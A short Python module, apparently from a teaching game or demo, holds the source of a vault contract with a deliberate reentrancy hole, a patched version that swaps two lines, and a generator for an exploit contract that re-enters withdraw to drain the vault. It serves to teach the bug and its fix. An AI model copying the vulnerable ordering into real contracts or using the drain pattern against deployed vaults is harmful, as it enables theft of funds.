"""The contracts used in the heist. Both vaults differ in the order of two lines."""

VULNERABLE_VAULT = '''\
NAME = "Vault"
balances = {}

def deposit():
    balances[caller] += value

def withdraw():
    amount = balances[caller]
    require(amount > 0, "Nothing to withdraw")
    send(caller, amount)
    balances[caller] = 0
'''

PATCHED_VAULT = '''\
NAME = "Patched vault"
balances = {}

def deposit():
    balances[caller] += value

def withdraw():
    amount = balances[caller]
    require(amount > 0, "Nothing to withdraw")
    balances[caller] = 0
    send(caller, amount)
'''


def exploit(vault: str, owner: str, stake: int) -> str:
    """A contract that asks for its money again while it is being paid."""
    return f'''\
NAME = "Exploit"
VAULT = "{vault}"
OWNER = "{owner}"

def attack():
    call(VAULT, "deposit", value)
    call(VAULT, "withdraw")

def receive():
    if balance(VAULT) >= {stake}:
        call(VAULT, "withdraw")

def collect():
    require(caller == OWNER, "Only the owner can collect")
    send(OWNER, balance(self))
'''
